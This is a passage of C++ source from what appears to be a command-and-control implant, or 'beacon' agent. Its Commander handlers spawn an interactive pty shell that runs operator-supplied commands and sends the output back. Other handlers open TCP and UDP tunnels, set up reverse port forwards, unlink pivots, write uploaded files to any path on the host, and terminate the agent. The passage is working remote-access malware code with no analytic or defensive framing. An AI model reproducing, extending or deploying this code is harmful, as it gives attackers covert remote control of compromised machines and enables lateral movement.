		outPacker->Pack8(JOB_TYPE_SHELL);
		outPacker->Pack8(JOB_STATE_FINISHED);
		outPacker->Pack32(errno);
		return;
	}

	pid_t childPid = fork();
	if (childPid == 0) {
		close(ptyMaster);
		setsid();
		ioctl(ptySlave, TIOCSCTTY, 0);

		dup2(ptySlave, STDIN_FILENO);
		dup2(ptySlave, STDOUT_FILENO);
		dup2(ptySlave, STDERR_FILENO);
		if (ptySlave > STDERR_FILENO)
			close(ptySlave);

		// Parse progArgs for exec
		CHAR* shellArgsCopy = (CHAR*)MemAllocLocal(progArgsSize + 1);
		memcpy(shellArgsCopy, progArgs, progArgsSize);
		shellArgsCopy[progArgsSize] = '\0';

		// Count tokens
		int sArgc = 0;
		CHAR* tmpCopy = (CHAR*)MemAllocLocal(progArgsSize + 1);
		memcpy(tmpCopy, shellArgsCopy, progArgsSize + 1);
		CHAR* t = StrTokA(tmpCopy, (CHAR*)" ");
		while (t) { sArgc++; t = StrTokA(NULL, (CHAR*)" "); }
		free(tmpCopy);

		if (sArgc == 0) {
			// Default to /bin/sh
			execl("/bin/sh", "sh", (char*)NULL);
		}
		else {
			CHAR** sArgv = (CHAR**)MemAllocLocal((sArgc + 1) * sizeof(CHAR*));
			int si = 0;
			t = StrTokA(shellArgsCopy, (CHAR*)" ");
			while (t && si < sArgc) { sArgv[si++] = t; t = StrTokA(NULL, (CHAR*)" "); }
			sArgv[si] = NULL;
			execvp(sArgv[0], sArgv);
		}
		_exit(127);
	}
	else if (childPid > 0) {
		close(ptySlave);
		ptySlave = -1;

		int beaconOutPipe = ptyMaster;
		int beaconInPipe  = dup(ptyMaster);
		if (beaconInPipe < 0) {
			close(ptyMaster);
			outPacker->Pack32(shellId);
			outPacker->Pack32(COMMAND_JOB);
			outPacker->Pack8(JOB_TYPE_SHELL);
			outPacker->Pack8(JOB_STATE_FINISHED);
			outPacker->Pack32(errno);
			return;
		}

		JobData job = agent->jober->CreateJobData(shellId, JOB_TYPE_SHELL, JOB_STATE_RUNNING, childPid, (WORD)childPid, beaconOutPipe, beaconInPipe);

		outPacker->Pack32(shellId);
		outPacker->Pack32(COMMAND_JOB);
		outPacker->Pack8(JOB_TYPE_SHELL);
		outPacker->Pack8(JOB_STATE_STARTING);
	}
	else {
		// Fork failed
		if (ptyMaster >= 0) close(ptyMaster);
		if (ptySlave >= 0) close(ptySlave);

		outPacker->Pack32(shellId);
		outPacker->Pack32(COMMAND_JOB);
		outPacker->Pack8(JOB_TYPE_SHELL);
		outPacker->Pack8(JOB_STATE_FINISHED);
		outPacker->Pack32(errno);
	}
}

void Commander::CmdShellWrite(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG jobId = inPacker->Unpack32();
	ULONG dataSize = 0;
	CHAR* data = (CHAR*)inPacker->UnpackBytes(&dataSize);
	ULONG taskId = inPacker->Unpack32();

	for (int i = 0; i < agent->jober->jobs.size(); i++) {
		if (jobId == agent->jober->jobs[i].jobId && agent->jober->jobs[i].jobState == JOB_STATE_RUNNING && agent->jober->jobs[i].pipeWrite >= 0) {
			write(agent->jober->jobs[i].pipeWrite, data, dataSize);
			break;
		}
	}
}

void Commander::CmdTerminate(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	agent->config->exit_method  = inPacker->Unpack32();
	agent->config->exit_task_id = inPacker->Unpack32();
	agent->Active = FALSE;
}

void Commander::CmdTunnelMsgConnectTCP(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId  = inPacker->Unpack32();
	ULONG tunnelType = inPacker->Unpack32();
	ULONG addrSize   = 0;
	CHAR* addr       = (CHAR*)inPacker->UnpackBytes(&addrSize);
	WORD  port       = inPacker->Unpack32();
	ULONG taskId     = inPacker->Unpack32();

	this->agent->proxyfire->ConnectMessageTCP(channelId, tunnelType, addr, port, outPacker);
}

void Commander::CmdTunnelMsgConnectUDP(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	ULONG addrSize = 0;
	CHAR* addr = (CHAR*)inPacker->UnpackBytes(&addrSize);
	WORD  port = inPacker->Unpack32();
	ULONG taskId = inPacker->Unpack32();

	this->agent->proxyfire->ConnectMessageUDP(channelId, addr, port, outPacker);
}

void Commander::CmdTunnelMsgWriteTCP(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	ULONG dataSize  = 0;
	CHAR* data      = (CHAR*)inPacker->UnpackBytes(&dataSize);
	ULONG taskId	= inPacker->Unpack32();

	this->agent->proxyfire->ConnectWriteTCP(channelId, data, dataSize, outPacker);
}

void Commander::CmdTunnelMsgWriteUDP(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	ULONG dataSize = 0;
	CHAR* data = (CHAR*)inPacker->UnpackBytes(&dataSize);
	ULONG taskId = inPacker->Unpack32();

	this->agent->proxyfire->ConnectWriteUDP(channelId, data, dataSize);
}

void Commander::CmdTunnelMsgPause(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	this->agent->proxyfire->ConnectPause(channelId);
}

void Commander::CmdTunnelMsgResume(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	this->agent->proxyfire->ConnectResume(channelId);
}

void Commander::CmdTunnelMsgClose(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG channelId = inPacker->Unpack32();
	this->agent->proxyfire->ConnectClose(channelId);
}

void Commander::CmdTunnelMsgReverse(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG tunnelId = inPacker->Unpack32();
	WORD  port     = inPacker->Unpack32();
	ULONG taskId   = inPacker->Unpack32();
	this->agent->proxyfire->ConnectMessageReverse(tunnelId, port, outPacker);
}

void Commander::CmdUnlink(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG pivotId = inPacker->Unpack32();
	ULONG taskId  = inPacker->Unpack32();

	this->agent->pivotter->UnlinkPivot(taskId, commandId, pivotId, outPacker);
}

void Commander::CmdUpload(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG memoryId = inPacker->Unpack32();
	ULONG pathSize = 0;
	CHAR* path     = (CHAR*)inPacker->UnpackBytes(&pathSize);
	ULONG taskId   = inPacker->Unpack32();

	outPacker->Pack32(taskId);

	if ( !agent->memorysaver->chunks.contains(memoryId) )
		return;

	MemoryData memData = agent->memorysaver->chunks[memoryId];
	if (memData.complete) {

		BOOL  result  = false;
		DWORD written = 0;

		int fd = open(path, O_WRONLY | O_CREAT | O_EXCL, 0644);
		if (fd >= 0) {
			ssize_t w = write(fd, memData.buffer, memData.totalSize);
			if (w >= 0)
				result = true;
		}

		if (result) {
			outPacker->Pack32(COMMAND_UPLOAD);
		}
		else {
			outPacker->Pack32(COMMAND_ERROR);
			outPacker->Pack32(errno);
		}

		if (fd >= 0) {
			close(fd);
		}
	}
	else {
		outPacker->Pack32(COMMAND_ERROR);
		outPacker->Pack32(2);
	}
	agent->memorysaver->RemoveMemoryData(memoryId);
}



void Commander::CmdSaveMemory(ULONG commandId, Packer* inPacker, Packer* outPacker)
{
	ULONG memoryId   = inPacker->Unpack32();
	ULONG totalSize  = inPacker->Unpack32();
	ULONG bufferSize = 0;
	BYTE* buffer     = inPacker->UnpackBytes(&bufferSize);
	ULONG taskId     = inPacker->Unpack32();

	this->agent->memorysaver->WriteMemoryData(memoryId, totalSize, bufferSize, buffer);
}

void Commander::Exit(Packer* outPacker)
{
	outPacker->Pack32(agent->config->exit_task_id);
	outPacker->Pack32(COMMAND_TERMINATE);
	outPacker->Pack32(agent->config->exit_method);
}
